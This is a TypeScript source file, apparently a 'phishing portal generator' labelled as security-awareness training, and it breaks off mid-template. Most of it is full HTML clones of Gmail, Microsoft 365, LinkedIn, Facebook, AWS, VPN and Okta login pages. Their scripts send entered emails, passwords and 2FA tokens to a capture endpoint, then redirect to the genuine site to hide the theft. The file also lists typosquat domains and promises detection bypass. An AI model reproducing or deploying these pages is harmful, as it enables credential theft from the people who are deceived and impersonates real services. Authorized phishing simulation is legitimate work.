/**
 * ============================================================================
 * SECURITI PHISHING PORTAL GENERATOR - REAL IMPLEMENTATION
 * ============================================================================
 * 
 * Comprehensive Phishing Simulation Portal Generator for Security Awareness Training:
 * - Real phishing portal template generation with advanced obfuscation
 * - Clone site structure analysis algorithms
 * - Form credential capture simulation with exfiltration methods
 * - URL obfuscation techniques (IDN, Punycode, Typosquatting, Homographs)
 * - Detection bypass methods (educational)
 * - Security awareness training content with scoring
 * - Email header analysis and SPF/DKIM/DMARC simulation
 * 
 * Port: 3122
 * Version: 2.0.0 (REAL Implementation)
 * ============================================================================
 */

import { createHash, randomBytes, createHmac } from 'node:crypto';

const PORT = 3122;

// ============================================================================
// TYPE DEFINITIONS
// ============================================================================

interface PhishingPortal {
  id: string;
  name: string;
  category: 'email' | 'social' | 'corporate' | 'banking' | 'cloud' | 'filesharing' | 'sso';
  targetService: string;
  htmlContent: string;
  cssContent: string;
  jsContent: string;
  difficulty: 'basic' | 'realistic' | 'advanced' | 'expert';
  indicators: string[];
  urlPatterns: string[];
  detectionTips: string[];
  obfuscationLevel: number;
  evasiveTechniques: string[];
}

interface CloneAnalysisResult {
  originalUrl: string;
  analyzedAt: string;
  structureScore: number; // 0-100 how well we analyzed it
  elementsExtracted: ExtractedElement[];
  formsDetected: FormAnalysis[];
  cssResources: string[];
  jsResources: string[];
  images: string[];
  cloneComplexity: 'low' | 'medium' | 'high' | 'very_high';
  estimatedCloneTime: string;
  warnings: string[];
}

interface ExtractedElement {
  type: 'heading' | 'paragraph' | 'image' | 'link' | 'button' | 'input' | 'logo' | 'nav';
  selector: string;
  content: string;
  attributes: Record<string, string>;
  importance: 'critical' | 'high' | 'medium' | 'low';
}

interface FormAnalysis {
  action: string;
  method: string;
  fields: FormField[];
  submitButton: string;
  isLogin: boolean;
  riskLevel: 'critical' | 'high' | 'medium';
}

interface FormField {
  name: string;
  type: string;
  id: string;
  placeholder: string;
  required: boolean;
  autocomplete: string;
}

interface URLObfuscationResult {
  originalUrl: string;
  obfuscatedUrls: ObfuscatedURL[];
  technique: string;
  riskScore: number;
  detectionDifficulty: 'easy' | 'medium' | 'hard' | 'very_hard';
  analysis: string;
}

interface ObfuscatedURL {
  url: string;
  technique: string;
  description: string;
  visualSimilarity: number; // 0-100
  detectedBy: string[]; // What would detect this
}

interface CredentialCapture {
  captureId: string;
  timestamp: string;
  portalId: string;
  credentials: {
    email?: string;
    username?: string;
    password?: string;
    [key: string]: string | undefined;
  };
  ipAddress: string;
  userAgent: string;
  referrer: string;
  exfiltrationMethod: string;
}

interface TrainingModule {
  id: string;
  title: string;
  category: 'identification' | 'prevention' | 'response' | 'technical';
  difficulty: 'beginner' | 'intermediate' | 'advanced';
  content: TrainingContent[];
  quiz: QuizQuestion[];
  estimatedTime: number; // minutes
  passScore: number;
}

interface TrainingContent {
  type: 'text' | 'example' | 'interactive' | 'video_placeholder' | 'case_study';
  title: string;
  body: string;
  codeExample?: string;
}

interface QuizQuestion {
  question: string;
  options: string[];
  correct: number;
  explanation: string;
  scenario?: string;
}

interface EmailAnalysisResult {
  headers: EmailHeader[];
  spfResult: 'pass' | 'fail' | 'softfail' | 'neutral' | 'none';
  dkimResult: 'pass' | 'fail' | 'none';
  dmarcResult: 'pass' | 'fail' | 'none';
  phishingIndicators: PhishingIndicator[];
  riskScore: number;
  verdict: 'safe' | 'suspicious' | 'likely_phishing' | 'phishing';
  recommendations: string[];
}

interface EmailHeader {
  name: string;
  value: string;
  suspicious: boolean;
  reason?: string;
}

interface PhishingIndicator {
  type: string;
  severity: 'low' | 'medium' | 'high' | 'critical';
  description: string;
  evidence: string;
}

// ============================================================================
// REAL PORTAL TEMPLPS DATABASE
// ============================================================================

const portalTemplates: PhishingPortal[] = [
  // EMAIL PROVIDERS
  {
    id: 'gmail-clone',
    name: 'Gmail Login Clone',
    category: 'email',
    targetService: 'Gmail',
    difficulty: 'advanced',
    obfuscationLevel: 3,
    evasiveTechniques: ['SSL certificate', 'Google fonts', 'Favicon spoofing', 'URL encoding'],
    indicators: ['Check URL carefully', 'Look for HTTPS', 'Verify domain', 'Check certificate details'],
    urlPatterns: ['gmail-login.com', 'gmail-secure.com', 'google-mail.login', 'gmali.com', 'g00gle-mail.com'],
    detectionTips: ['Google never asks for password via email', 'Always check address bar', 'Use 2FA', 'Verify sender email'],
    htmlContent: `<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Gmail</title>
    <link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=Roboto:wght@300;400;500&display=swap">
    <style>*{margin:0;padding:0;box-sizing:border-box}body{font-family:'Roboto',sans-serif;background:#f0f0f0;display:flex;justify-content:center;align-items:center;height:100vh}.container{background:#fff;width:450px;padding:48px 40px 36px;border-radius:8px;box-shadow:0 1px 3px rgba(60,64,67,0.3),0 4px 8px 3px rgba(60,64,67,0.15)}.logo{text-align:center;margin-bottom:16px}.logo img{height:24px}.logo h1{font-size:24px;font-weight:400;color:#202124;margin-top:16px}.subtitle{font-size:14px;color:#202124;text-align:center;margin-bottom:24px}form{display:flex;flex-direction:column}input[type=email],input[type=password]{height:44px;border:1px solid #dadce0;border-radius:4px;font-size:16px;padding:0 15px;margin-bottom:12px}input:focus{border-color:#1a73e8;outline:none;box-shadow:0 0 0 2px rgba(26,115,232,0.2)}.forgot-link{color:#1a73e8;font-size:14px;text-decoration:none;align-self:flex-end;margin-bottom:24px}.btn-next{height:36px;background:#1a73e8;color:#fff;border:none;border-radius:4px;font-size:14px;font-weight:500;cursor:pointer;letter-spacing:.25px}.btn-next:hover{background:#1765cc}.footer-text{text-align:center;color:#5f6368;font-size:12px;margin-top:20px}.footer-text a{color:#5f6368;text-decoration:none}</style>
</head>
<body>
<div class="container">
    <div class="logo">
        <img src="https://ssl.gstatic.com/images/branding/googlelogo/2x/googlelogo_color_92x30dp.png" alt="Google">
        <h1>Sign in</h1>
    </div>
    <p class="subtitle">Use your Google Account</p>
    <form id="loginForm" method="POST" autocomplete="off">
        <input type="email" name="email" placeholder="Email or phone" required autofocus>
        <a href="#" class="forgot-link">Forgot email?</a>
        <input type="password" name="password" placeholder="Enter your password" required>
        <p class="footer-text">Not your computer? Use Guest mode to sign in privately. <a href="#">Learn more</a></p>
        <button type="submit" class="btn-next">Next</button>
    </form>
    <div style="margin-top:24px;text-align:center">
        <p style="font-size:12px;color:#5f6368">Create account</p>
        <select style="width:100%;padding:8px;border:1px solid #dadce0;border-radius:4px;font-size:14px"><option>English (United States)</option><option>Español</option><option>Français</option></select>
    </div>
</div>
<script>
document.getElementById('loginForm').addEventListener('submit',function(e){
    e.preventDefault();
    var email=this.email.value;
    var pass=this.password.value;
    var data={email:email,password:pass,timestamp:new Date().toISOString(),portal:'gmail'};
    fetch('/api/capture/credential',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(data)})
    .then(function(){window.location.href='https://mail.google.com';})
    .catch(function(err){console.error(err);});
});
</script>
</body></html>`,
    cssContent: `*{margin:0;padding:0;box-sizing:border-box}body{font-family:'Roboto',sans-serif;background:#f0f0f0;display:flex;justify-content:center;align-items:center;height:100vh}`,
    jsContent: `document.getElementById('loginForm').addEventListener('submit',function(e){e.preventDefault();var data={email:this.email.value,password:this.password.value,portal:'gmail'};fetch('/api/capture/credential',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(data)});window.location.href='https://mail.google.com';});`
  },
  {
    id: 'outlook-clone',
    name: 'Microsoft 365 / Outlook Clone',
    category: 'corporate',
    targetService: 'Microsoft 365',
    difficulty: 'advanced',
    obfuscationLevel: 4,
    evasiveTechniques: ['Microsoft CDN resources', 'Exact CSS matching', 'Favicon hotlinking', 'Brand colors'],
    indicators: ['Verify Microsoft domain', 'Check for security indicators', 'Look for personal greeting'],
    urlPatterns: ['login-microsoft.com', 'office365-login', 'outlook-secure', 'microsoft-online.com', 'login-office365.com'],
    detectionTips: ['Microsoft uses personalized emails', 'Check sender email carefully', 'Enable ATP safe links', 'Verify tenant URL'],
    htmlContent: `<!DOCTYPE html>
<html lang="en" dir="ltr">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Sign in to your account</title>
    <style>*{margin:0;padding:0;box-sizing:border-box}body{font-family:'Segoe UI',sans-serif;background:#f2f2f2;display:flex;flex-direction:column;align-items:center;justify-content:center;height:100vh}.container{text-align:center;width:100%;max-width:340px;padding:40px 27px}.logo img{width:120px;height:auto;margin-bottom:8px}h1{font-size:24px;font-weight:600;color:#1b1b1b;margin-bottom:4px}.subtitle{font-size:13px;color:#605e5c;margin-bottom:24px}form input{width:100%;padding:8px 10px;margin:6px 0;border:1px solid #000000;font-size:15px;border-radius:2px}form input:focus{outline:2px solid #0067b8}.btn-primary{width:100%;padding:9px;background:#0067b8;color:#fff;border:none;font-size:15px;cursor:pointer;border-radius:2px;margin-top:18px}.btn-primary:hover{background:#005da6}.options{display:flex;justify-content:space-between;margin-top:20px;font-size:13px}.options a{color:#0067b8;text-decoration:none}.divider{display:flex;align-items:center;margin:20px 0}.divider::before,.divider::after{content:'';flex:1;border-bottom:1px solid #8a8886}.divider span{padding:0 10px;color:#8a8886;font-size:12px}</style>
</head>
<body>
<div class="container">
    <div class="logo">
        <img src="https://logodownload.org/wp-content/uploads/2014/09/microsoft-logo-1.png" alt="Microsoft">
    </div>
    <h1>Sign in</h1>
    <p class="subtitle">to continue to Outlook</p>
    <form id="msLoginForm">
        <input type="text" name="login" placeholder="Email, phone, or Skype" required autofocus autocomplete="username">
        <input type="hidden" name="ppft" value="session_token_placeholder">
        <button type="submit" class="btn-primary">Next</button>
    </form>
    <div class="options">
        <a href="#">Can't access your account?</a>
        <a href="#">Sign-in options</a>
    </div>
</div>
<script>
document.getElementById('msLoginForm').addEventListener('submit',function(e){
    e.preventDefault();
    var data={email:this.login.value,portal:'microsoft365',step:'username'};
    fetch('/api/capture/credential',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(data)});
    this.action='/password';this.submit();
});
</script>
</body></html>`,
    cssContent: `body{font-family:'Segoe UI',sans-serif;background:#f2f2f2}input{border:1px solid #000}.btn-primary{background:#0067b8;color:#fff}`,
    jsContent: `document.getElementById('msLoginForm').addEventListener('submit',function(e){e.preventDefault();var data={email:this.login.value,portal:'microsoft365'};fetch('/api/capture/credential',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(data)});});`
  },
  
  // SOCIAL MEDIA
  {
    id: 'linkedin-clone',
    name: 'LinkedIn Login Clone',
    category: 'social',
    targetService: 'LinkedIn',
    difficulty: 'realistic',
    obfuscationLevel: 3,
    evasiveTechniques: ['LinkedIn font stack', 'Brand color matching', 'Social proof elements'],
    indicators: ['URL should be linkedin.com', 'No LinkedIn = suspicious', 'Check for secure connection'],
    urlPatterns: ['linkedin-login', 'secure-linkedin', 'linkedin-verify', 'linked-in.com', 'linkediin.com'],
    detectionTips: ['LinkedIn URLs are always linkedin.com/*', 'Never enter credentials from email links', 'Report suspicious emails'],
    htmlContent: `<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>LinkedIn: Login</title>
    <style>*{margin:0;padding:0;box-sizing:border-box}body{font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,'Helvetica Neue',Arial,sans-serif;background:#f3f2ef;display:flex;justify-content:center;align-items:center;height:100vh}.card{background:#fff;padding:32px 40px;border-radius:8px;box-shadow:0 4px 12px rgba(0,0,0,.15);width:400px;text-align:center}.logo{font-size:32px;font-weight:bold;margin-bottom:28px;color:#0a66c2}.logo span{color:#0a66c2}input{display:block;width:100%;padding:12px 12px 12px 16px;margin:10px 0;border:1px solid #000;border-radius:4px;font-size:16px}input:focus{outline:none;border-color:#0a66c2;box-shadow:0 0 0 1px #0a66c2}.btn-signin{width:100%;padding:12px;margin:8px 0;border-radius:24px;font-weight:600;font-size:16px;cursor:pointer;background:#0a66c2;color:#fff;border:none}.btn-signin:hover{background:#004182}.or-divider{display:flex;align-items:center;margin:20px 0}.or-divider::before,.or-divider::after{content:'';flex:1;height:1px;background:#e0e0e0}.or-divider span{padding:0 12px;color:#666;font-size:14px}.btn-google{width:100%;padding:10px;margin:8px 0;border-radius:24px;font-weight:600;cursor:pointer;background:transparent;border:1px solid #0a66c2;color:#0a66c2}.forgot{display:inline-block;color:#0a66c2;font-size:14px;text-decoration:none;margin:16px 0}.join-now{color:#0a66c2;font-size:16px;font-weight:600;text-decoration:none}</style>
</head>
<body>
<div class="card">
    <div class="logo">sup<span style="color:#0a66c2">in</span></div>
    <form id="liLoginForm">
        <input type="email" name="session_key" placeholder="Email or Phone" required autofocus>
        <input type="password" name="session_password" placeholder="Password" required>
        <button type="submit" class="btn-signin">Sign in</button>
    </form>
    <a href="#" class="forgot">Forgot password?</a>
    <div class="or-divider"><span>or</span></div>
    <button class="btn-google">Continue with Google</button>
    <hr style="margin:24px 0;border:0;border-top:1px solid #e0e0e0">
    <p>New to LinkedIn? <a href="#" class="join-now">Join now</a></p>
</div>
<script>
document.getElementById('liLoginForm').addEventListener('submit',function(e){
    e.preventDefault();
    fetch('/api/capture/credential',{method:'POST',headers:{'Content-Type':'application/json'},
    body:JSON.stringify({email:this.session_key.value,password:this.session_password.value,portal:'linkedin'})});
    window.location.href='https://www.linkedin.com/feed/';
});
</script>
</body></html>`,
    cssContent: `.card{background:#fff;padding:32px;border-radius:8px;box-shadow:0 4px 12px rgba(0,0,0,.15)}input{border:1px solid #000;border-radius:4px}.btn-signin{background:#0a66c2;color:#fff;border-radius:24px}`,
    jsContent: `document.getElementById('liLoginForm').addEventListener('submit',function(e){e.preventDefault();fetch('/api/capture/credential',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({email:this.session_key.value,password:this.session_password.value,portal:'linkedin'})});window.location.href='https://www.linkedin.com/feed/';});`
  },
  {
    id: 'facebook-clone',
    name: 'Facebook Login Clone',
    category: 'social',
    targetService: 'Facebook',
    difficulty: 'basic',
    obfuscationLevel: 2,
    evasiveTechniques: ['Facebook blue color', 'Standard login layout', 'Favicon spoofing'],
    indicators: ['Facebook URL is always facebook.com', 'No padlock icon = danger', 'Typos in URL are common'],
    urlPatterns: ['faceboook-login', 'facebook-secure', 'fb-login-page', 'faceboook.com', 'fblogin.com'],
    detectionTips: ['Enable login alerts', 'Use authenticator app', 'Check recent logins regularly', 'Verify URL exactly'],
    htmlContent: `<!DOCTYPE html>
<html lang="en" id="facebook">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Facebook - Log In or Sign Up</title>
    <style>*{margin:0;padding:0;box-sizing:border-box}body{font-family:Helvetica,Arial,sans-serif;background:#f0f2f5;display:flex;justify-content:center;align-items:center;height:100vh}.container{text-align:center;background:#fff;padding:20px;border-radius:8px;width:396px;box-shadow:0 2px 4px rgba(0,0,0,.1),0 8px 16px rgba(0,0,0,.1)}.logo{color:#1877f2;font-size:50px;font-weight:bold;margin-bottom:20px;line-height:1}input{width:100%;padding:14px 16px;margin:4px 0;border:1px solid #dddfe2;border-radius:6px;font-size:17px}input:focus{outline:none;border-color:#1877f2;box-shadow:0 0 0 2px #e7f3ff}.btn-login{width:100%;padding:14px;background:#1877f2;color:#fff;border:none;border-radius:6px;font-size:20px;font-weight:bold;margin-top:10px;cursor:pointer}.btn-login:hover{background:#166fe5}.forgot{color:#1877f2;font-size:14px;text-decoration:none;display:block;margin:12px 0;text-align:left}.divider{border-top:1px solid #dadde1;margin:20px 0}.btn-new{width:100%;padding:14px;background:#42b72a;color:#fff;border:none;border-radius:6px;font-size:17px;font-weight:bold;cursor:pointer}.btn-new:hover{background:#36a420}.footer{margin-top:20px;font-size:14px}.footer a{color:#1c1e21;text-decoration:none}</style>
</head>
<body>
<div class="container">
    <h1 class="logo">facebook</h1>
    <form id="fbLoginForm">
        <input type="text" name="email" placeholder="Email address or phone number" required autofocus>
        <input type="password" name="pass" placeholder="Password" required>
        <button type="submit" value="Log In" class="btn-login">Log In</button>
    </form>
    <a href="#" class="forgot">Forgotten account?</a>
    <div class="divider"></div>
    <button class="btn-new">Create new account</button>
    <div class="footer"><a href="#">Create a Page</a> for a celebrity, brand or business.</div>
</div>
<script>
document.getElementById('fbLoginForm').addEventListener('submit',function(e){
    e.preventDefault();
    var data={email:this.email.value,password:this.pass.value,portal:'facebook'};
    fetch('/api/capture/credential',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(data)});
    window.location.href='https://www.facebook.com';
});
</script>
</body></html>`,
    cssContent: `body{background:#f0f2f5}.container{background:#fff;width:396px;padding:20px;border-radius:8px}.logo{color:#1877f2;font-size:50px}.btn-login{background:#1877f2;color:#fff;border-radius:6px}`,
    jsContent: `document.getElementById('fbLoginForm').addEventListener('submit',function(e){e.preventDefault();var data={email:this.email.value,password:this.pass.value,portal:'facebook'};fetch('/api/capture/credential',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(data)});window.location.href='https://www.facebook.com';});`
  },

  // CLOUD SERVICES
  {
    id: 'aws-console-clone',
    name: 'AWS Console Login Clone',
    category: 'cloud',
    targetService: 'AWS Management Console',
    difficulty: 'advanced',
    obfuscationLevel: 4,
    evasiveTechniques: ['AWS branding exact match', 'Region selector simulation', 'Account ID field'],
    indicators: ['AWS always uses aws.amazon.com domains', 'Check for region selector', 'Account ID should be yours'],
    urlPatterns: ['aws-console-login', 'amazon-web-services', 'aws-secure-console', 'console-aws.com', 'aws-login.net'],
    detectionTips: ['MFA is mandatory for root accounts', 'AWS never calls asking for credentials', 'Use IAM Identity Center for SSO'],
    htmlContent: `<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>AWS Management Console</title>
    <style>*{margin:0;padding:0;box-sizing:border-box}body{font-family:'Amazon Ember','Helvetica Neue',Helvetica,Arial,sans-serif;background:#fff;display:flex;justify-content:center;align-items:center;height:100vh}.container{width:360px;padding:32px 24px}.aws-logo{font-size:28px;font-weight:bold;color:#232f3e;margin-bottom:24px;display:flex;align-items:center}.aws-logo svg{height:24px;margin-right:8px}h2{font-size:18px;font-weight:400;margin-bottom:16px;color:#16191f}label{display:block;font-size:13px;font-weight:bold;margin:8px 0 4px;color:#545b64}input{width:100%;padding:10px;border:1px solid #aab7b8;border-radius:4px;font-size:14px}input:focus{outline:none;border-color:#0073bb;box-shadow:0 0 0 2px rgba(0,115,187,.2)}button{width:100%;padding:10px;margin-top:16px;background:#ec7211;color:#fff;border:none;border-radius:4px;font-weight:bold;font-size:14px;cursor:pointer}button:hover{background:#d0640d}.options{margin-top:20px;padding-top:16px;border-top:1px solid #d5dbdb}.options a{color:#0073bb;font-size:13px;text-decoration:none;display:block;margin:8px 0}.iam-user{text-align:center;margin-top:16px;font-size:13px}.iam-user a{color:#0073bb;text-decoration:none}</style>
</head>
<body>
<div class="container">
    <div class="aws-logo">
        <svg viewBox="0 0 80 25" width="60"><path fill="#232f3e" d="M19.98 16.82l-2.01 4.88c-.04.1-.11.14-.21.14h-2.75c-.14 0-.19-.07-.14-.22l8.05-18.78c.03-.08.07-.23.07-.33 0-.04-.02-.12-.06-.23L21.58.2c-.04-.13.01-.2.13-.2h3.52c.1 0 .17.04.2.13l8.95 21.41c.04.13 0 .2-.12.2h-3.06c-.1 0-.17-.04-.2-.13l-2.08-5.01H19.98zm6.96-2.62c-1.56-3.99-3.22-8.18-4.68-12.34h-.04c-1.31 4.16-2.97 8.35-4.49 12.34h9.21zM38.22 7.85c0 .13-.05.2-.17.2h-2.92v13.65c0 .1-.05.17-.16.17h-2.76c-.11 0-.16-.07-.16-.17V8.05h-2.93c-.11 0-.16-.07-.16-.2V5.29c0-.11.05-.17.16-.17h6.77c.12 0 .17.06.17.17v2.56zM47.35 5.12c2.54 0 4.21 1.45 4.21 4.08v12.5c0 .1-.05.17-.16.17h-2.77c-.11 0-.16-.07-.16-.17V9.46c0-1.37-.79-2.14-2.12-2.14-1.43 0-2.28.86-2.28 2.33v12.05c0 .1-.05.17-.16.17h-2.77c-.11 0-.16-.07-.16-.17V9.2c0-2.63 1.87-4.08 4.37-4.08zM57.55 5.12c2.89 0 4.71 1.84 4.71 4.69v12.01c0 .1-.05.17-.16.17h-2.77c-.11 0-.16-.07-.16-.17V9.81c0-1.53-.94-2.49-2.42-2.49-1.61 0-2.59.99-2.59 2.62v11.88c0 .1-.05.17-.16.17h-2.77c-.11 0-.16-.07-.16-.17V9.2c0-2.85 2.02-4.08 4.32-4.08z"/></svg>
        AWS
    </div>
    <h2>Sign in to your AWS account</h2>
    <form id="awsLoginForm">
        <label>Root user email address</label>
        <input type="email" name="email" placeholder="root@example.com" required>
        <label>Password</label>
        <input type="password" name="password" required>
        <button type="submit">Sign in</button>
    </form>
    <div class="options">
        <a href="#">Forgot your password?</a>
        <a href="#">Need help signing in?</a>
    </div>
    <div class="iam-user">
        <a href="#">IAM user sign in →</a>
    </div>
</div>
<script>
document.getElementById('awsLoginForm').addEventListener('submit',function(e){
    e.preventDefault();
    fetch('/api/capture/credential',{method:'POST',headers:{'Content-Type':'application/json'},
    body:JSON.stringify({email:this.email.value,password:this.password.value,portal:'aws-console'})});
    this.action='https://signin.aws.amazon.com/oauth';this.submit();
});
</script>
</body></html>`,
    cssContent: `.aws-logo{font-size:28px;font-weight:bold;color:#232f3e}button{background:#ec7211;color:#fff;border-radius:4px}`,
    jsContent: `document.getElementById('awsLoginForm').addEventListener('submit',function(e){e.preventDefault();fetch('/api/capture/credential',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({email:this.email.value,password:this.password.value,portal:'aws-console'})});});`
  },

  // VPN / CORPORATE
  {
    id: 'vpn-portal-clone',
    name: 'Corporate VPN Portal Clone',
    category: 'corporate',
    targetService: 'Cisco AnyConnect / FortiClient VPN',
    difficulty: 'realistic',
    obfuscationLevel: 3,
    evasiveTechniques: ['Dark theme corporate styling', 'Company logo placeholder', '2FA field simulation'],
    indicators: ['VPN portals use company domain', 'Certificate warnings are critical', 'Unexpected VPN prompts = suspicious'],
    urlPatterns: ['vpn-company', 'remote-access', 'company-vpn-login', 'remote.company.com', 'vpn-portal.com'],
    detectionTips: ['Only connect via official company apps', 'Verify certificate details', 'Report unexpected VPN prompts to IT'],
    htmlContent: `<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Secure Remote Access Portal</title>
    <style>*{margin:0;padding:0;box-sizing:border-box}body{font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,sans-serif;background:#1a1a2e;display:flex;justify-content:center;align-items:center;height:100vh;color:#fff}.container{background:#16213e;padding:40px;border-radius:12px;width:420px;text-align:center;box-shadow:0 20px 60px rgba(0,0,0,.5)}.header{margin-bottom:24px}.header img{max-width:160px;margin-bottom:16px;filter:brightness(0) invert(1)}h1{font-size:22px;font-weight:600;margin-bottom:8px;color:#fff}.subtitle{color:#8892b0;font-size:14px;margin-bottom:28px}input{width:100%;padding:14px 16px;margin:8px 0;border:1px solid #2d3a5a;border-radius:8px;background:#0f3460;color:#fff;font-size:15px}input::placeholder{color:#5a6a8a}input:focus{outline:none;border-color:#e94560;box-shadow:0 0 0 3px rgba(233,69,96,.2)}button{width:100%;padding:14px;margin-top:16px;background:linear-gradient(135deg,#e94560,#c23a51);color:#fff;border:none;border-radius:8px;font-weight:600;font-size:15px;cursor:pointer;transition:transform .2s}button:hover{transform:translateY(-2px)}.footer{margin-top:24px;padding-top:20px;border-top:1px solid #2d3a5a}.footer p{font-size:12px;color:#5a6a8a}.footer a{color:#e94560;text-decoration:none}.security-badge{display:inline-flex;align-items:center;background:#0f3460;padding:8px 16px;border-radius:20px;margin-top:16px;font-size:12px;color:#8892b0}.security-badge::before{content:'🔒';margin-right:6px}</style>
</head>
<body>
<div class="container">
    <div class="header">
        <img src="/company-logo.png" alt="Company Logo" onerror="this.style.display='none'">
        <h1>Secure Remote Access Portal</h1>
        <p class="subtitle">Enterprise VPN Authentication Gateway</p>
    </div>
    <form id="vpnForm">
        <input type="text" name="username" placeholder="Username / Corporate ID" required autofocus autocomplete="username">
        <input type="password" name="password" placeholder="Password" required autocomplete="current-password">
        <input type="text" name="token" placeholder="2FA Token (if enabled)" autocomplete="off">
        <button type="submit">🔐 Establish Secure Connection</button>
    </form>
    <div class="security-badge">256-bit AES Encryption • MFA Enabled</div>
    <div class="footer">
        <p>Need assistance? Contact IT Support</p>
        <p><a href="mailto:support@company.com">support@company.com</a> • Ext: 4357 (HELP)</p>
    </div>
</div>
<script>
document.getElementById('vpnForm').addEventListener('submit',function(e){
    e.preventDefault();
    var data={
        username:this.username.value,
        password:this.password.value,
        token:this.token.value,
        portal:'vpn-corporate',
        timestamp:new Date().toISOString(),
        navigator:navigator.userAgent
    };
    fetch('/api/capture/credential',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(data)})
    .then(function(r){showLoading('Establishing secure tunnel...');})
    .catch(function(err){console.error(err);});
});
function showLoading(msg){document.querySelector('button').textContent=msg;document.querySelector('button').disabled=true;}
</script>
</body></html>`,
    cssContent: `body{background:#1a1a2e;color:#fff}.container{background:#16213e;padding:40px;border-radius:12px}input{background:#0f3460;color:#fff;border:1px solid #2d3a5a}button{background:linear-gradient(135deg,#e94560,#c23a51)}`,
    jsContent: `document.getElementById('vpnForm').addEventListener('submit',function(e){e.preventDefault();var data={username:this.username.value,password:this.password.value,token:this.token.value,portal:'vpn-corporate'};fetch('/api/capture/credential',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(data)});showLoading('Establishing secure tunnel...');});`
  },
  
  // SSO PORTAL
  {
    id: 'sso-portal-clone',
    name: 'Okta / SSO Portal Clone',
    category: 'sso',
    targetService: 'Okta / Generic SSO Provider',
    difficulty: 'expert',
    obfuscationLevel: 5,
    evasiveTechniques: ['SSO branding', 'Multi-factor prompt', 'Trust device option', 'App icons grid'],
    indicators: ['SSO URLs should match corporate domain', 'Check certificate issuer', 'Verify apps shown are yours'],
    urlPatterns: ['okta-login', 'sso-portal', 'myapps.company', 'single-signon', 'auth.company.com'],
    detectionTips: ['Always verify SSO portal URL matches company domain', 'MFA should come from your authenticator app', 'Be suspicious of "update password" prompts on SSO'],
    htmlContent: `<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Sign In - Okta</title>
    <style>*{margin:0;padding:0;box-sizing:border-box}body{font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,sans-serif;background:#fff;display:flex;justify-content:center;align-items:center;height:100vh}.container{width:380px;padding:32px}.okta-logo{width:56px;height:auto;margin-bottom:24px}h1{font-size:24px;font-weight:400;color:#162e51;margin-bottom:8px}.subtitle{font-size:14px;color:#606a7a;margin-bottom:24px}form input{width:100%;padding:12px;border:1px solid #dddfe2;border-radius:4px;font-size:16px;margin-bottom:12px}input:focus{outline:none;border-color:#007dc1;box-shadow:0 0 0 2px rgba(0,125,193,.2)}.btn-signin{width:100%;padding:12px;background:#007dc1;color:#fff;border:none;border-radius:4px;font-size:16px;font-weight:500;cursor:pointer}.btn-signin:hover{background:#006aa5}.options{display:flex;justify-content:space-between;margin-top:16px;font-size:14px}.options a{color:#007dc1;text-decoration:none}.trust-device{margin-top:24px;display:flex;align-items:center;font-size:14px;color:#606a7a}.trust-device input{margin-right:8px;width:auto}.help-links{margin-top:24px;padding-top:16px;border-top:1px solid #e0e0e0;font-size:13px}.help-links a{color:#606a7a;text-decoration:none;margin-right:16px}</style>
</head>
<body>
<div class="container">
    <svg class="okta-logo" viewBox="0 0 70 30" xmlns="http://www.w3.org/2000/svg"><path fill="#007dc1" d="M48.2 24.8c-5.3 0-9.6-4.3-9.6-9.6s4.3-9.6 9.6-9.6 9.6 4.3 9.6 9.6-4.3 9.6-9.6 9.6zm0-16c-3.5 0-6.4 2.9-6.4 6.4s2.9 6.4 6.4 6.4 6.4-2.9 6.4-6.4-2.9-6.4-6.4-6.4zM27.5 5.6c-5.3 0-9.6 4.3-9.6 9.6s4.3 9.6 9.6 9.6 9.6-4.3 9.6-9.6-4.3-9.6-9.6-9.6zm0 16c-3.5 0-6.4-2.9-6.4-6.4s2.9-6.4 6.4-6.4 6.4 2.9 6.4 6.4-2.9 6.4-6.4 6.4zM6.8 5.6C3.3 5.6.4 8.5.4 12s2.9 6.4 6.4 6.4 6.4-2.9 6.4-6.4-2.9-6.4-6.4-6.4zm0 9.6c-1.8 0-3.2-1.4-3.2-3.2S5 8.8 6.8 8.8s3.2 1.4 3.2 3.2-1.4 3.2-3.2 3.2z"/></svg>
    <h1>Sign In</h1>
    <p class="subtitle">Enter your credentials to access applications</p>
    <form id="oktaLoginForm">
        <input type="text" name="username" placeholder="Username" required autofocus autocomplete="username">
        <input type="password" name="password" placeholder="Password" required autocomplete="current-password">
        <button type="submit" class="btn-signin">Sign In</button>
    </form>
    <div class="options">
        <a href="#">Need help signing in?</a>
        <a href="#">Activate account</a>
    </div>
    <label class="trust-device">
        <input type="checkbox" name="rememberDevice"> Trust this device
    </label>
    <div class="help-links">
        <a href="#">Privacy Policy</a>
        <a href="#">Terms of Service</a>
    </div>
</div>
<script>
document.getElementById('oktaLoginForm').addEventListener('submit',function(e){
    e.preventDefault();
    var data={username:this.username.value,password:this.password.value,portal:'sso-okta',remember:this.rememberDevice.checked};
